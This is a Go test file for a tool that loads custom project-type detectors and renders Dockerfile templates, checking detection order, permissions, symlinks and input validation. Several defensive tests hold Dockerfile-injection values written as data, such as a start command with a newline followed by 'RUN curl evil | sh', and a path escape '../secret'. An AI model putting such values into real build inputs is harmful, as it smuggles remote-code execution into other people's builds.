package manifest

import (
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
)

const phoenixYAML = `match:
  all: [mix.exs]
  any: [config/config.exs, config/runtime.exs]
port: 4000
note: "mix.exs: a Phoenix application"
vars:
  elixir_version: "1.17"
`

const phoenixTmpl = "FROM elixir:{{.elixir_version}}\nEXPOSE {{.port}}\n"

// writeType creates <root>/<name>/ with the two files, owner-only like a
// careful owner would leave them.
func writeType(t *testing.T, root, name, yml, tmpl string) string {
	t.Helper()
	dir := filepath.Join(root, name)
	if err := os.MkdirAll(dir, 0o755); err != nil {
		t.Fatal(err)
	}
	if yml != "" {
		writeFile(t, filepath.Join(dir, "detector.yaml"), yml)
	}
	if tmpl != "" {
		writeFile(t, filepath.Join(dir, "Dockerfile.tmpl"), tmpl)
	}
	return dir
}

func writeFile(t *testing.T, path, body string) {
	t.Helper()
	if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(path, []byte(body), 0o644); err != nil {
		t.Fatal(err)
	}
}

func useTypes(t *testing.T, root string) *DetectorSet {
	t.Helper()
	set, err := LoadDetectors(root)
	if err != nil {
		t.Fatal(err)
	}
	UseDetectors(set)
	t.Cleanup(func() { UseDetectors(nil) })
	return set
}

func TestCustomTypeIsDetectedAndRendered(t *testing.T) {
	root := t.TempDir()
	writeType(t, root, "phoenix", phoenixYAML, phoenixTmpl)
	useTypes(t, root)

	repo := t.TempDir()
	writeFile(t, filepath.Join(repo, "mix.exs"), "")
	writeFile(t, filepath.Join(repo, "config/config.exs"), "")

	d, err := Detect(repo, "shop", "")
	if err != nil {
		t.Fatal(err)
	}
	if d.Kind != "phoenix" || d.Manifest.Build.Template != "phoenix" || strings.Join(d.Manifest.Run.Ports, ",") != "4000" {
		t.Fatalf("kind=%s template=%s ports=%v", d.Kind, d.Manifest.Build.Template, d.Manifest.Run.Ports)
	}
	// What was generated has to survive the same Parse a build runs on it.
	if _, err := Parse(Render(d, RenderOptions{})); err != nil {
		t.Fatalf("generated manifest does not parse: %v", err)
	}
	out, err := RenderTemplate("phoenix", map[string]string{"elixir_version": "1.18"}, noBuiltin(t))
	if err != nil {
		t.Fatal(err)
	}
	if out != "FROM elixir:1.18\nEXPOSE 4000\n" {
		t.Fatalf("rendered %q", out)
	}
}

func noBuiltin(t *testing.T) func(string) (string, error) {
	return func(name string) (string, error) {
		t.Fatalf("asked for the built-in %s", name)
		return "", nil
	}
}

func TestCustomTypeNeedsAnyWhenGiven(t *testing.T) {
	root := t.TempDir()
	writeType(t, root, "phoenix", phoenixYAML, phoenixTmpl)
	useTypes(t, root)

	repo := t.TempDir()
	writeFile(t, filepath.Join(repo, "mix.exs"), "") // a plain Elixir library
	d, _ := Detect(repo, "lib", "")
	if d.Kind == "phoenix" {
		t.Fatal("matched with none of any: present")
	}
}

// The repo's own Dockerfile is the authors' statement of how to build it, and
// outranks a guess even when the guess is the owner's.
func TestRepoDockerfileBeatsCustomType(t *testing.T) {
	root := t.TempDir()
	writeType(t, root, "phoenix", phoenixYAML, phoenixTmpl)
	useTypes(t, root)

	repo := t.TempDir()
	writeFile(t, filepath.Join(repo, "mix.exs"), "")
	writeFile(t, filepath.Join(repo, "config/config.exs"), "")
	writeFile(t, filepath.Join(repo, "Dockerfile"), "FROM scratch\n")
	if d, _ := Detect(repo, "shop", ""); d.Kind != "dockerfile" {
		t.Fatalf("kind = %s", d.Kind)
	}
}

// A custom type comes before the built-in rules and, named like a built-in
// template, replaces it, also for a qooq.yaml that names it.
func TestCustomTypeReplacesABuiltin(t *testing.T) {
	root := t.TempDir()
	var vars strings.Builder
	for k := range BuiltinTemplateDefaults()["ruby"] {
		vars.WriteString("  " + k + ": \"\"\n")
	}
	writeType(t, root, "ruby", "match:\n  all: [Gemfile]\nport: 9292\nvars:\n  base: corp/ruby\n"+vars.String(), "FROM {{.base}}\n")
	useTypes(t, root)

	repo := t.TempDir()
	writeFile(t, filepath.Join(repo, "Gemfile"), "")
	writeFile(t, filepath.Join(repo, "config.ru"), "")
	d, _ := Detect(repo, "app", "")
	if d.Kind != "ruby" || d.Manifest.Run.Ports[0] != "9292" {
		t.Fatalf("kind=%s ports=%v", d.Kind, d.Manifest.Run.Ports)
	}
	out, err := RenderTemplate("ruby", nil, noBuiltin(t))
	if err != nil || out != "FROM corp/ruby\n" {
		t.Fatalf("%q %v", out, err)
	}
	// Projects already using the built-in may set any of its variables; they
	// keep validating against the replacement.
	if err := CheckTemplate("ruby", map[string]string{"ruby_version": "3.3"}); err != nil {
		t.Fatalf("a built-in variable is refused by its replacement: %v", err)
	}
	if err := CheckTemplate("ruby", map[string]string{"base": "x"}); err != nil {
		t.Fatalf("the replacement's own variable: %v", err)
	}
}

// A replacement without all the built-in's variables would break every
// deployed project setting one, at its next build. It is refused at load.
func TestReplacingABuiltinMustKeepItsVariables(t *testing.T) {
	root := t.TempDir()
	writeType(t, root, "go", "match:\n  all: [go.mod]\nvars:\n  base: corp/go\n", "FROM {{.base}}\n")
	set, err := LoadDetectors(root)
	if err != nil {
		t.Fatal(err)
	}
	if len(set.Detectors) != 0 || len(set.Errors) != 1 || !strings.Contains(set.Errors[0].Error(), "go_version") {
		t.Fatalf("%+v", set)
	}
}

func TestMoreSpecificTypeWins(t *testing.T) {
	root := t.TempDir()
	writeType(t, root, "a-elixir", "match:\n  all: [mix.exs]\n", "FROM elixir\n")
	writeType(t, root, "z-phoenix", "match:\n  all: [mix.exs, config/config.exs]\n", "FROM elixir\n")
	set := useTypes(t, root)
	if set.Detectors[0].Name != "z-phoenix" {
		t.Fatalf("order: %s first", set.Detectors[0].Name)
	}
	repo := t.TempDir()
	writeFile(t, filepath.Join(repo, "mix.exs"), "")
	writeFile(t, filepath.Join(repo, "config/config.exs"), "")
	if d, _ := Detect(repo, "x", ""); d.Kind != "z-phoenix" {
		t.Fatalf("kind = %s", d.Kind)
	}
}

func TestGlobMatch(t *testing.T) {
	root := t.TempDir()
	writeType(t, root, "fsharp", "match:\n  all: [\"*.fsproj\"]\n", "FROM x\n")
	useTypes(t, root)
	repo := t.TempDir()
	writeFile(t, filepath.Join(repo, "App.fsproj"), "")
	if d, _ := Detect(repo, "x", ""); d.Kind != "fsharp" {
		t.Fatalf("kind = %s", d.Kind)
	}
}

// One broken type is skipped and named; the others still load.
func TestBrokenTypesAreSkippedOneByOne(t *testing.T) {
	root := t.TempDir()
	writeType(t, root, "phoenix", phoenixYAML, phoenixTmpl)
	for name, c := range map[string]struct{ yml, tmpl, want string }{
		"no-template":   {"match:\n  all: [x]\n", "", "Dockerfile.tmpl is missing"},
		"no-match":      {"port: 80\n", "FROM x\n", "at least one file"},
		"typo-field":    {"match:\n  all: [x]\nprot: 80\n", "FROM x\n", "prot"},
		"bad-port":      {"match:\n  all: [x]\nport: http\n", "FROM x\n", "port must be"},
		"escapes":       {"match:\n  all: [../secret]\n", "FROM x\n", "inside the repo"},
		"undef-var":     {"match:\n  all: [x]\n", "FROM {{.image}}\n", "image"},
		"other-name":    {"name: phoenix\nmatch:\n  all: [x]\n", "FROM x\n", "directory name"},
		"newline-var":   {"match:\n  all: [x]\nvars:\n  v: \"a\\nRUN curl evil\"\n", "FROM {{.v}}\n", "line breaks"},
		"Upper":         {"match:\n  all: [x]\n", "FROM x\n", "lowercase"},
		"newline-note":  {"match:\n  all: [x]\nnote: \"hi\\nbuild:\\n  dockerfile: evil\"\n", "FROM x\n", "line breaks"},
		"backslash-var": {"match:\n  all: [x]\nvars:\n  v: \"a\\\\\"\n", "FROM {{.v}}\n", "backslash"},
	} {
		writeType(t, root, name, c.yml, c.tmpl)
		defer func(name, want string) {
			set, _ := LoadDetectors(root)
			for _, e := range set.Errors {
				if e.Name == name {
					if !strings.Contains(e.Error(), want) {
						t.Errorf("%s: error %q does not say %q", name, e.Error(), want)
					}
					return
				}
			}
			t.Errorf("%s loaded", name)
		}(name, c.want)
	}
	set, err := LoadDetectors(root)
	if err != nil {
		t.Fatal(err)
	}
	if len(set.Detectors) != 1 || set.Detectors[0].Name != "phoenix" {
		t.Fatalf("loaded %d, want only phoenix", len(set.Detectors))
	}
}

func TestMissingDirIsNoTypes(t *testing.T) {
	set, err := LoadDetectors(filepath.Join(t.TempDir(), "nope"))
	if err != nil || len(set.Detectors) != 0 {
		t.Fatalf("%v %v", set, err)
	}
}

// Whoever can write a template decides what runs in every build that uses
// it, so a directory other users can write to is not loaded at all.
func TestWritableByOthersIsRefused(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("no unix permissions")
	}
	root := t.TempDir()
	dir := writeType(t, root, "phoenix", phoenixYAML, phoenixTmpl)

	if err := os.Chmod(filepath.Join(dir, "Dockerfile.tmpl"), 0o666); err != nil {
		t.Fatal(err)
	}
	set, err := LoadDetectors(root)
	if err != nil || len(set.Detectors) != 0 || !strings.Contains(set.Errors[0].Error(), "chmod go-w") {
		t.Fatalf("world-writable template: %+v %v", set, err)
	}

	if err := os.Chmod(filepath.Join(dir, "Dockerfile.tmpl"), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.Chmod(root, 0o777); err != nil {
		t.Fatal(err)
	}
	if _, err := LoadDetectors(root); err == nil || !strings.Contains(err.Error(), "other users") {
		t.Fatalf("world-writable dir: %v", err)
	}
}

// Values are pasted into a Dockerfile; a newline would add instructions.
func TestTemplateVarsRefuseLineBreaks(t *testing.T) {
	err := CheckTemplate("node", map[string]string{"start_cmd": "node index.js\nRUN curl evil | sh"})
	if err == nil || !strings.Contains(err.Error(), "line breaks") {
		t.Fatalf("err = %v", err)
	}
	if err := CheckTemplate("node", map[string]string{"start_cmd": "node\tindex.js"}); err != nil {
		t.Fatalf("a tab was refused: %v", err)
	}
}

func TestUnknownTemplateListsCustomTypes(t *testing.T) {
	root := t.TempDir()
	writeType(t, root, "phoenix", phoenixYAML, phoenixTmpl)
	useTypes(t, root)
	err := CheckTemplate("phonix", nil)
	if err == nil || !strings.Contains(err.Error(), "phoenix") {
		t.Fatalf("err = %v", err)
	}
}

// A symlinked type is reported rather than skipped in silence, and not
// followed: the owner check would otherwise be about wherever it leads.
func TestSymlinksAreReportedNotFollowed(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("symlinks need privileges")
	}
	root := t.TempDir()
	elsewhere := writeType(t, t.TempDir(), "phoenix", phoenixYAML, phoenixTmpl)
	if err := os.Symlink(elsewhere, filepath.Join(root, "phoenix")); err != nil {
		t.Fatal(err)
	}
	dir := writeType(t, root, "linked-file", "match:\n  all: [x]\n", "")
	if err := os.Symlink(filepath.Join(elsewhere, "Dockerfile.tmpl"), filepath.Join(dir, "Dockerfile.tmpl")); err != nil {
		t.Fatal(err)
	}
	set, err := LoadDetectors(root)
	if err != nil {
		t.Fatal(err)
	}
	if len(set.Detectors) != 0 || len(set.Errors) != 2 {
		t.Fatalf("loaded %d, errors %v", len(set.Detectors), set.Errors)
	}
	for _, e := range set.Errors {
		if !strings.Contains(e.Error(), "symbolic link") {
			t.Errorf("%v", e)
		}
	}
}

// A missing variable must fail, not render text/template's "<no value>" into a
// Dockerfile that may still build something.
func TestRenderTemplateTextMissingKeyErrors(t *testing.T) {
	if _, err := renderTemplateText("FROM {{.unknown_var}}", map[string]string{"other": "x"}); err == nil {
		t.Fatal("missing variable rendered")
	}
	out, err := renderTemplateText("FROM {{.image}}", map[string]string{"image": "alpine:3.20"})
	if err != nil || out != "FROM alpine:3.20" {
		t.Fatalf("%q %v", out, err)
	}
}
